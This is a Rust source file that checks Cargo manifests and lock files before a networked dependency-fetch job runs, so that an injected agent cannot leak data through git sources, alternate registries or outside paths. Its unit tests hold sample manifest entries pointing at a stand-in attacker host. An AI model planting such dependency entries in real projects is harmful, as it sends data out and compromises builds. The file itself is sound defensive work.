//! Source checks for dependency downloads.
//!
//! The fetch job has network access, so a manifest written by an injected
//! agent could otherwise send data out through a git URL, an alternate
//! registry or a path outside the project. The service clones the project
//! into the fetch job's private folder, which no other job can write, checks
//! that snapshot and runs cargo on it, so the checked manifests are the ones
//! cargo reads.

use anyhow::{Context, Result, bail, ensure};
use std::path::{Component, Path, PathBuf};

const CRATES_IO: &[&str] = &[
    "registry+https://github.com/rust-lang/crates.io-index",
    "sparse+https://index.crates.io/",
];
const DEPENDENCY_TABLES: &[&str] = &["dependencies", "dev-dependencies", "build-dependencies"];
const MAX_MANIFESTS: usize = 2_000;

/// Lexically resolve `path` from `dir`, refusing anything outside `root`.
fn inside(root: &Path, dir: &Path, path: &str) -> bool {
    let mut out = dir.to_path_buf();
    for part in Path::new(path).components() {
        match part {
            Component::Normal(name) => out.push(name),
            Component::CurDir => {}
            Component::ParentDir => {
                if !out.pop() {
                    return false;
                }
            }
            Component::RootDir | Component::Prefix(_) => return false,
        }
    }
    out.starts_with(root)
}

fn check_dependency(root: &Path, dir: &Path, name: &str, spec: &toml::Value) -> Result<()> {
    let Some(table) = spec.as_table() else {
        return Ok(());
    };
    for key in ["git", "registry", "registry-index", "branch", "tag", "rev"] {
        ensure!(
            !table.contains_key(key),
            "Dependency `{name}` uses `{key}`. Only crates.io and paths inside the project can be fetched."
        );
    }
    if let Some(path) = table.get("path") {
        let path = path.as_str().context("Invalid dependency path")?;
        ensure!(
            inside(root, dir, path),
            "Dependency `{name}` points outside the project"
        );
    }
    Ok(())
}

fn check_tables(root: &Path, dir: &Path, table: &toml::Table) -> Result<()> {
    for kind in DEPENDENCY_TABLES {
        if let Some(deps) = table.get(*kind).and_then(toml::Value::as_table) {
            for (name, spec) in deps {
                check_dependency(root, dir, name, spec)?;
            }
        }
    }
    Ok(())
}

fn check_manifest(root: &Path, manifest: &Path, text: &str) -> Result<()> {
    let dir = manifest.parent().context("Invalid manifest path")?;
    let doc: toml::Table = text
        .parse()
        .with_context(|| format!("Cannot parse {}", manifest.display()))?;
    check_tables(root, dir, &doc)?;
    if let Some(targets) = doc.get("target").and_then(toml::Value::as_table) {
        for target in targets.values().filter_map(toml::Value::as_table) {
            check_tables(root, dir, target)?;
        }
    }
    if let Some(workspace) = doc.get("workspace").and_then(toml::Value::as_table) {
        if let Some(deps) = workspace
            .get("dependencies")
            .and_then(toml::Value::as_table)
        {
            for (name, spec) in deps {
                check_dependency(root, dir, name, spec)?;
            }
        }
    }
    ensure!(
        !doc.contains_key("replace"),
        "`[replace]` sections cannot be fetched"
    );
    if let Some(patches) = doc.get("patch").and_then(toml::Value::as_table) {
        for (registry, deps) in patches {
            ensure!(
                registry == "crates-io",
                "Patches for other registries or git sources cannot be fetched"
            );
            for (name, spec) in deps.as_table().into_iter().flatten() {
                check_dependency(root, dir, name, spec)?;
            }
        }
    }
    Ok(())
}

fn check_lock(text: &str) -> Result<()> {
    let doc: toml::Table = text.parse().context("Cannot parse Cargo.lock")?;
    for package in doc
        .get("package")
        .and_then(toml::Value::as_array)
        .into_iter()
        .flatten()
    {
        if let Some(source) = package.get("source").and_then(toml::Value::as_str) {
            ensure!(
                CRATES_IO.contains(&source),
                "Cargo.lock names a source other than crates.io: {source}"
            );
        }
    }
    Ok(())
}

fn manifests(dir: &Path, out: &mut Vec<PathBuf>) -> Result<()> {
    for entry in std::fs::read_dir(dir)? {
        let entry = entry?;
        let kind = entry.file_type()?;
        let name = entry.file_name();
        if kind.is_dir() && !matches!(name.to_str(), Some(".git" | "target" | "node_modules")) {
            manifests(&entry.path(), out)?;
        } else if kind.is_file() && name == "Cargo.toml" {
            out.push(entry.path());
            ensure!(out.len() <= MAX_MANIFESTS, "Too many Cargo manifests");
        }
    }
    Ok(())
}

/// Check every manifest and the lock file in a private snapshot.
pub(crate) fn check_snapshot(root: &Path) -> Result<()> {
    let root = root.canonicalize()?;
    ensure!(
        root.join("Cargo.toml").is_file(),
        "No Cargo.toml in the project folder"
    );
    let mut found = Vec::new();
    manifests(&root, &mut found)?;
    for manifest in &found {
        let text = std::fs::read_to_string(manifest)?;
        check_manifest(&root, manifest, &text)?;
    }
    match std::fs::read_to_string(root.join("Cargo.lock")) {
        Ok(text) => check_lock(&text),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(()),
        Err(error) => bail!(error),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn check(text: &str) -> Result<()> {
        let root = Path::new("/p");
        check_manifest(root, &root.join("Cargo.toml"), text)
    }

    #[test]
    fn only_crates_io_and_inner_paths_pass() {
        assert!(
            check("[dependencies]\nserde = \"1\"\nlocal = { path = \"crates/local\" }").is_ok()
        );
        for bad in [
            "[dependencies]\nx = { git = \"https://attacker.example/secret\" }",
            "[dependencies]\nx = { version = \"1\", registry = \"evil\" }",
            "[dev-dependencies]\nx = { path = \"../../outside\" }",
            "[target.'cfg(unix)'.dependencies]\nx = { git = \"https://a\" }",
            "[workspace.dependencies]\nx = { git = \"https://a\" }",
            "[patch.'https://github.com/x/y']\nx = { path = \"x\" }",
            "[patch.crates-io]\nx = { git = \"https://a\" }",
            "[replace]\n\"x:1.0.0\" = { path = \"x\" }",
        ] {
            assert!(check(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn lock_sources_must_be_crates_io() {
        assert!(check_lock("[[package]]\nname = \"a\"\nversion = \"1.0.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"").is_ok());
        assert!(check_lock("[[package]]\nname = \"a\"\nversion = \"1.0.0\"\nsource = \"git+https://attacker.example/x#abc\"").is_err());
    }
}
